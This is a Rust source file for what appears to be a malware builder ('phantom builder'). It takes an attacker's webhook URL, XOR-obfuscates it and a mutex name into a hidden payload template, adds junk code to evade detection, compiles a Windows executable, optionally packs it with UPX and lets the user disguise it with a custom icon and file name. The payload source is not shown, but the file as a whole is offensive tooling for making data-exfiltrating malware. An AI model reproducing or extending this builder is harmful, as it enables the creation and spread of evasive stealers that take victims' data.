use crate::junk;
use rand::Rng;
use sha2::{Digest, Sha256};
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc::Sender;

const TPL_MAIN: &str = include_str!("../assets/payload_main.rs");
const TPL_CARGO: &str = include_str!("../assets/payload_Cargo.toml");
const TPL_BUILD: &str = include_str!("../assets/payload_build.rs");
const TPL_MANIFEST: &str = include_str!("../assets/app.manifest");

#[derive(Clone, Copy, PartialEq)]
pub enum Lvl {
    Info,
    Ok,
    Warn,
    Err,
    Dim,
}

pub enum Msg {
    Line(Lvl, String),
    Done,
}

#[derive(Clone)]
pub struct Job {
    pub webhook: String,
    pub fname: String,
    pub outdir: PathBuf,
    pub junk: u8,
    pub mutex_rand: bool,
    pub icon: Option<PathBuf>,
    pub upx: bool,
}

pub fn find_cargo() -> Option<PathBuf> {
    if let Ok(p) = std::env::var("PATH") {
        for dir in std::env::split_paths(&p) {
            let c = dir.join("cargo.exe");
            if c.is_file() {
                return Some(c);
            }
        }
    }
    let home = std::env::var("USERPROFILE").ok()?;
    let c = Path::new(&home).join(".cargo").join("bin").join("cargo.exe");
    c.is_file().then_some(c)
}

fn say(tx: &Sender<Msg>, l: Lvl, s: impl Into<String>) {
    let _ = tx.send(Msg::Line(l, s.into()));
}

pub fn run(job: Job, tx: Sender<Msg>) {
    let t0 = std::time::Instant::now();
    let root = std::env::temp_dir().join(format!("phantombuilder_{}", junk::hex(4)));
    let proj = root.join("phantom");
    let result = std::panic::catch_unwind(|| build(&job, &proj, &tx, t0));
    if result.is_err() {
        say(&tx, Lvl::Err, "[-] worker panicked");
    }
    let _ = std::fs::remove_dir_all(&root);
    let _ = tx.send(Msg::Done);
}

fn build(job: &Job, proj: &Path, tx: &Sender<Msg>, t0: std::time::Instant) -> Result<(), String> {
    let cargo = find_cargo().ok_or("cargo not found on PATH or in %USERPROFILE%\\.cargo\\bin")?;
    std::fs::create_dir_all(proj.join("src")).map_err(|e| e.to_string())?;

    let mut rng = rand::thread_rng();
    let xkey: u8 = if job.junk >= 1 { rng.gen_range(1..=255) } else { 0 };
    let mutex = if job.mutex_rand {
        format!("Local\\{}", junk::hex(12))
    } else {
        "Local\\phantom_static".to_string()
    };

    say(tx, Lvl::Info, format!(
        "[*] phantom builder 1.0 // junk={} upx={} mutex_rand={}",
        job.junk, job.upx, job.mutex_rand
    ));

    let (pre, calls) = junk::gen_junk(job.junk, &mut rng);
    let src = TPL_MAIN
        .replace("{{JUNK_PREAMBLE}}", &pre)
        .replace("{{JUNK_CALLS}}", &calls)
        .replace("{{SEND_CALL}}", if job.junk >= 3 { "send_flat(&hook, &out);" } else { "send(&hook, &out);" })
        .replace("{{WEBHOOK_OBF}}", &junk::xor_encode(&job.webhook, xkey))
        .replace("{{MUTEX_OBF}}", &junk::xor_encode(&mutex, xkey))
        .replace("{{XOR_KEY}}", &xkey.to_string());

    let w = |p: PathBuf, d: &str| std::fs::write(p, d).map_err(|e| e.to_string());
    w(proj.join("src").join("main.rs"), &src)?;
    w(proj.join("Cargo.toml"), TPL_CARGO)?;
    w(proj.join("build.rs"), TPL_BUILD)?;
    w(proj.join("app.manifest"), TPL_MANIFEST)?;

    let mut rc = String::from("1 24 \"app.manifest\"\n");
    if let Some(icon) = &job.icon {
        std::fs::copy(icon, proj.join("app.ico")).map_err(|e| e.to_string())?;
        rc.push_str("IDI_ICON1 ICON \"app.ico\"\n");
    }
    w(proj.join("app.rc"), &rc)?;

    say(tx, Lvl::Dim, format!("[*] mutex    : {mutex}"));
    say(tx, Lvl::Dim, format!("[*] xor key  : {xkey:#04x}"));
    say(tx, Lvl::Dim, format!("[*] workdir  : {}", proj.display()));
    say(tx, Lvl::Info, "[*] cargo build --release");

    let mut child = Command::new(&cargo)
        .args(["build", "--release"])
        .current_dir(proj)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("spawn failed: {e}"))?;

    let out = child.stdout.take().unwrap();
    let err = child.stderr.take().unwrap();
    let tx2 = tx.clone();
    let t = std::thread::spawn(move || {
        for l in BufReader::new(err).lines().map_while(Result::ok) {
            let _ = tx2.send(Msg::Line(Lvl::Err, format!("    {l}")));
        }
    });
    for l in BufReader::new(out).lines().map_while(Result::ok) {
        say(tx, Lvl::Dim, format!("    {l}"));
    }
    let _ = t.join();
    let code = child.wait().map_err(|e| e.to_string())?;
    if !code.success() {
        say(tx, Lvl::Err, format!("[-] cargo exited {:?}", code.code()));
        return Ok(());
    }

    let built = proj.join("target").join("release").join("phantom.exe");
    if !built.is_file() {
        say(tx, Lvl::Err, "[-] build succeeded but binary is missing");
        return Ok(());
    }
    say(tx, Lvl::Ok, format!("[+] compiled {} bytes", len(&built)));

    if job.upx {
        match which_upx() {
            None => say(tx, Lvl::Warn, "[!] upx not on PATH, skipping compression"),
            Some(upx) => {
                say(tx, Lvl::Info, "[*] upx --best --lzma");
                let o = Command::new(upx)
                    .args(["--best", "--lzma"])
                    .arg(&built)
                    .output()
                    .map_err(|e| e.to_string())?;
                for l in String::from_utf8_lossy(&o.stdout).lines().chain(
                    String::from_utf8_lossy(&o.stderr).lines(),
                ) {
                    say(tx, Lvl::Dim, format!("    {l}"));
                }
                if o.status.success() {
                    say(tx, Lvl::Ok, "[+] compressed");
                } else {
                    say(tx, Lvl::Err, "[-] upx failed");
                }
            }
        }
    }

    let final_p = job.outdir.join(&job.fname);
    if final_p.exists() {
        let bak = job.outdir.join(format!("{}.bak", job.fname));
        std::fs::copy(&final_p, &bak).map_err(|e| e.to_string())?;
        say(tx, Lvl::Warn, format!("[!] existing file backed up to {}", bak.display()));
    }
    std::fs::copy(&built, &final_p).map_err(|e| e.to_string())?;

    let bytes = std::fs::read(&final_p).map_err(|e| e.to_string())?;
    let hash = format!("{:x}", Sha256::digest(&bytes));
    say(tx, Lvl::Ok, format!("[+] output   : {}", final_p.display()));
    say(tx, Lvl::Ok, format!("[+] size     : {} bytes", bytes.len()));
    say(tx, Lvl::Ok, format!("[+] sha256   : {hash}"));
    say(tx, Lvl::Ok, format!("[+] done in {:.1}s", t0.elapsed().as_secs_f32()));
    Ok(())
}

fn len(p: &Path) -> u64 {
    std::fs::metadata(p).map(|m| m.len()).unwrap_or(0)
}

fn which_upx() -> Option<PathBuf> {
    let p = std::env::var("PATH").ok()?;
    std::env::split_paths(&p)
        .map(|d| d.join("upx.exe"))
        .find(|c| c.is_file())
}